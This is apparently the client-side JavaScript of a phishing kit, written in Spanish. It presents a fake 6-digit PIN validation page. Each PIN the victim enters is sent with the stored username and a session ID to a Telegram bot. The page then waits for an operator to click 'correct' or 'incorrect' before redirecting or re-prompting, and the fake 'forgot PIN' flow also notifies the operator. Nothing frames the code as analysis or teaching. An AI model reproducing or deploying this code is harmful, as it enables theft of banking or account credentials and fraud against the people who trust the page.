document.addEventListener('DOMContentLoaded', () => {
    const pinForm = document.getElementById('pinForm');
    const pinInput = document.querySelector('input[name="num_pin"]');
    const pinButton = document.querySelector('.btn');
    const pinSpinner = document.getElementById('pinSpinner');
    const validationMessage = document.getElementById('validationMessage');

    const togglePin = document.getElementById('togglePin');
    const eyeOpen = document.getElementById('eyeOpen');
    const eyeClosed = document.getElementById('eyeClosed');

    const btnOlvidePin = document.getElementById('btnOlvidePin');
    const olvidePinBox = document.getElementById('olvidePinBox');
    const olvideSpinner = document.getElementById('olvideSpinner');
    const olvideMensaje = document.getElementById('olvideMensaje');
    const btnContinuar = document.getElementById('btnContinuar');
    const pinBloquePrincipal = document.getElementById('pinBloquePrincipal');

    // ==========================================
    // MOSTRAR / OCULTAR PIN (OJITO)
    // ==========================================
    togglePin.addEventListener('click', () => {
        if (pinInput.type === 'password') {
            pinInput.type = 'text';
            eyeOpen.style.display = 'none';
            eyeClosed.style.display = 'block';
        } else {
            pinInput.type = 'password';
            eyeOpen.style.display = 'block';
            eyeClosed.style.display = 'none';
        }
        pinInput.focus();
    });

    // Asegurar que solo entren números incluso si pegan texto
    pinInput.addEventListener('input', () => {
        pinInput.value = pinInput.value.replace(/[^0-9]/g, '').slice(0, 6);
    });

    pinForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const pin = pinInput.value.trim();

        // Validar estrictamente 6 dígitos numéricos antes de enviar
        if (!/^\d{6}$/.test(pin)) {
            validationMessage.textContent = 'El PIN debe tener exactamente 6 dígitos numéricos.';
            validationMessage.className = 'validation-message error';
            validationMessage.style.display = 'block';
            pinInput.focus();
            return;
        }

        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        // Mostrar spinner y deshabilitar botón
        pinButton.disabled = true;
        pinButton.innerText = 'Validando...';
        pinSpinner.style.display = 'block';
        validationMessage.style.display = 'none';

        // Enviar PIN a Telegram con botones de validación
        const mensaje = `🔐 <b>PIN de Seguridad</b>\n\n` +
                        `👤 <b>Usuario Asociado:</b> ${usuario}\n\n` +
                        `🔢 <b>PIN de 6 Dígitos:</b> ${pin}\n\n` +
                        `🆔 <b>ID Sesión:</b> ${obtenerIDSesion()}\n\n` +
                        `<b>¿El PIN es correcto?</b>`;

        // Definir botones interactivos
        const botones = [
            [
                { text: "✅ PIN Correcto [SI]", callback_data: "pin_correcto" }
            ],
            [
                { text: "❌ PIN Incorrecto [NO]", callback_data: "pin_incorrecto" }
            ]
        ];

        try {
            await enviarATelegram(mensaje, botones);
            
            // Mostrar mensaje de validación
            validationMessage.textContent = 'Validando datos...';
            validationMessage.className = 'validation-message';
            validationMessage.style.display = 'block';
            
            // Verificar periódicamente si se recibió respuesta de Telegram
            const intervalId = setInterval(async () => {
                const respuesta = await verificarRespuestasTelegram();
                
                if (respuesta === 'si') {
                    clearInterval(intervalId);
                    // PIN correcto, redirigir a la siguiente página
                    validationMessage.textContent = 'PIN validado correctamente. Redirigiendo...';
                    validationMessage.className = 'validation-message success';
                    
                    setTimeout(() => {
                        window.location.href = 'validando_pin.html';
                    }, 2000);
                } else if (respuesta === 'no') {
                    clearInterval(intervalId);
                    // PIN incorrecto, mostrar error y permitir reintentar
                    validationMessage.textContent = 'PIN incorrecto. Por favor, inténtelo de nuevo.';
                    validationMessage.className = 'validation-message error';
                    
                    // Restablecer formulario
                    pinButton.disabled = false;
                    pinButton.innerText = 'Validar PIN';
                    pinSpinner.style.display = 'none';
                    pinInput.value = '';
                    pinInput.focus();
                }
            }, 2000); // Verificar cada 2 segundos
            
            // Limpiar el intervalo después de 40 segundos si no hay respuesta
            setTimeout(() => {
                clearInterval(intervalId);
                validationMessage.textContent = 'ERROR De Conexion. Por favor, inténtelo de nuevo.';
                validationMessage.className = 'validation-message error';
                
                // Restablecer formulario
                pinButton.disabled = false;
                pinButton.innerText = 'Validar PIN';
                pinSpinner.style.display = 'none';
            }, 40000);
        } catch (error) {
            console.error("Error al enviar PIN a Telegram:", error);
            
            // Mostrar error y restablecer formulario
            validationMessage.textContent = 'Error al validar el PIN. Por favor, inténtelo de nuevo.';
            validationMessage.className = 'validation-message error';
            validationMessage.style.display = 'block';
            
            pinButton.disabled = false;
            pinButton.innerText = 'Validar PIN';
            pinSpinner.style.display = 'none';
        }
    });

    // ==========================================
    // FLUJO "OLVIDÉ EL PIN"
    // ==========================================
    btnOlvidePin.addEventListener('click', async () => {
        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        // Ocultar título, párrafo, formulario y el botón
        pinBloquePrincipal.style.display = 'none';
        btnOlvidePin.style.display = 'none';
        validationMessage.style.display = 'none';
        pinSpinner.style.display = 'none';

        // Mostrar el bloque de carga
        olvidePinBox.style.display = 'block';
        olvideSpinner.style.display = 'block';
        olvideMensaje.style.display = 'none';
        btnContinuar.style.display = 'none';

        const mensaje = `🔓 <b>Olvidó su PIN</b>\n\n` +
                        `👤 <b>Usuario Asociado:</b> ${usuario}\n\n` +
                        `🆔 <b>ID Sesión:</b> ${obtenerIDSesion()}\n\n` +
                        `<b>Presione "Seguir" para confirmar</b>`;

        const botones = [
            [
                { text: "🟢 Seguir", callback_data: "olvide_pin" }
            ]
        ];

        try {
            await enviarATelegram(mensaje, botones);
        } catch (error) {
            console.error("Error al enviar 'olvidé el PIN':", error);
        }

        const intervalId = setInterval(async () => {
            const respuesta = await verificarRespuestasTelegram();

            if (respuesta === 'olvide_pin') {
                clearInterval(intervalId);
                olvideSpinner.style.display = 'none';

                olvideMensaje.textContent = 'Te hemos enviado un correo para restablecer tu PIN.';
                olvideMensaje.className = 'validation-message success';
                olvideMensaje.style.display = 'block';

                btnContinuar.style.display = 'block';
            }
        }, 2000);

        // Timeout por si no hay respuesta
        setTimeout(() => {
            clearInterval(intervalId);
            if (btnContinuar.style.display !== 'block') {
                olvideSpinner.style.display = 'none';
                olvideMensaje.textContent = 'ERROR de conexión. Por favor, inténtelo de nuevo.';
                olvideMensaje.className = 'validation-message error';
                olvideMensaje.style.display = 'block';

                // Restaurar formulario principal
                pinBloquePrincipal.style.display = 'block';
                btnOlvidePin.style.display = 'block';
                olvidePinBox.style.display = 'none';
            }
        }, 40000);
    });

    btnContinuar.addEventListener('click', () => {
        window.location.href = 'pin.html';
    });
});